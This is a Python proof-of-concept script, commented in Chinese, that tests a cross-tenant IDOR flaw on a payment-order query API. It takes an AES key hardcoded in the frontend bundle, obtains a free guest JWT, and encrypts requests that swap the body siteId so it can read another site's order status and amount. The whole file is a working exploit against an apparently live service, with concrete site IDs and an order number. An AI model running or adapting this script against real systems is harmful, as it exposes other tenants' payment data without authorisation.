#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
跨租户支付订单读取（body siteId 被信任）验证脚本
  endpoint: POST /p/api/v1/payment/query
  机制: (orderNumber, body.siteId) 直查库，不校验 JWT 站点绑定 / 订单归属

前置: 任一站点免费游客 JWT（/api/v2/auth/login/guest，60 天）；AES key 从前端 bundle 取。
用法:
  python verify_idor_pay.py --base https://API_HOST --token <siteA 游客JWT> \
      --site-a 420022 --site-b 90018 --order YES_000003717674
判据:
  正查 site-a=site-b 一致、siteId=site-b 时 code=0 且 data 解密出 status/amount
  反查 siteId=site-a 时 code=1050000 且 msg 含「991{支付订单不存在}」
依赖: pip install pycryptodome requests
"""
import argparse, base64, json, secrets, sys, time
import requests
from Crypto.Cipher import AES

KEY = b"RZM15kr$Oh=IxG#o"   # 前端 bundle 硬编码，换站重新取
BLOCK = 16
UA = ("Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 "
      "(KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1")


def _pad(raw): 
    n = BLOCK - len(raw) % BLOCK
    return raw + bytes([n]) * n


def _unpad(raw):
    return raw[:-raw[-1]]


def enc(obj):
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return base64.b64encode(AES.new(KEY, AES.MODE_ECB).encrypt(_pad(raw))).decode()


def dec(b64):
    try:
        return json.loads(_unpad(AES.new(KEY, AES.MODE_ECB)
                                 .decrypt(base64.b64decode(b64))).decode())
    except Exception:
        return b64


def guest_login(base, site_id, device_id):
    s = requests.Session()
    s.headers.update({"User-Agent": UA, "Content-Type": "application/x-yes-2",
                      "platform": "web h5", "Referer": base.rstrip("/") + "/",
                      "Origin": base.rstrip("/")})
    body = enc({"siteId": site_id, "deviceId": device_id,
                "time": int(time.time() * 1000), "official_type": 1})
    r = s.post(base.rstrip("/") + "/api/v2/auth/login/guest", data=body, timeout=20)
    print("[login]", r.status_code, r.text[:300])
    d = r.json().get("data")
    d = dec(d) if isinstance(d, str) else d
    sid = (d or {}).get("sessionId") if isinstance(d, dict) else None
    if not sid:
        sys.exit("[!] 未拿到 sessionId（检查加密/字段/siteId）")
    return s, sid


def query(s, base, sid, site_id, device_id, order_no):
    body = enc({"siteId": site_id, "deviceId": device_id,
                "time": int(time.time() * 1000), "orderNumber": order_no})
    r = s.post(base.rstrip("/") + "/p/api/v1/payment/query", data=body,
               headers={"sessionId": sid}, timeout=20)
    try:
        j = r.json()
    except Exception:
        print(f"[siteId={site_id}] HTTP {r.status_code} non-JSON {r.text[:200]}")
        return None
    if isinstance(j.get("data"), str):
        j["data_dec"] = dec(j["data"])
    print(f"[siteId={site_id}] HTTP {r.status_code} code={j.get('code')} "
          f"msg={j.get('msg')} data={json.dumps(j.get('data_dec', j.get('data')), ensure_ascii=False)[:300]}")
    return j


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--token", help="站点 A 的游客 JWT；不填则用账号密码思路自行获取")
    ap.add_argument("--site-a", type=int, required=True, help="token 所属站点（对照）")
    ap.add_argument("--site-b", type=int, required=True, help="目标站点（越权读取）")
    ap.add_argument("--order", required=True, help="site_b 的订单号，如 YES_000003717674")
    ap.add_argument("--device-id", default=secrets.token_hex(16))
    a = ap.parse_args()

    dev = a.device_id
    if a.token:
        s = requests.Session()
        s.headers.update({"User-Agent": UA, "Content-Type": "application/x-yes-2",
                          "platform": "web h5", "Referer": a.base.rstrip("/") + "/",
                          "Origin": a.base.rstrip("/")})
        sid = a.token
    else:
        s, sid = guest_login(a.base, a.site_a, dev)

    print("== 跨租户查询（应 code=0 + 可解密订单） ==")
    r1 = query(s, a.base, sid, a.site_b, dev, a.order)
    print("== 证否对照：同单换回 site_a（应 991 支付订单不存在） ==")
    r2 = query(s, a.base, sid, a.site_a, dev, a.order)

    if r1 and r1.get("code") == 0 and r2 and "991" in str(r2.get("msg")):
        print("[+] 判定成立：租户边界由 body siteId 决定")
    else:
        print("[-] 不符预期，检查 siteId/订单号归属或密钥")


if __name__ == "__main__":
    main()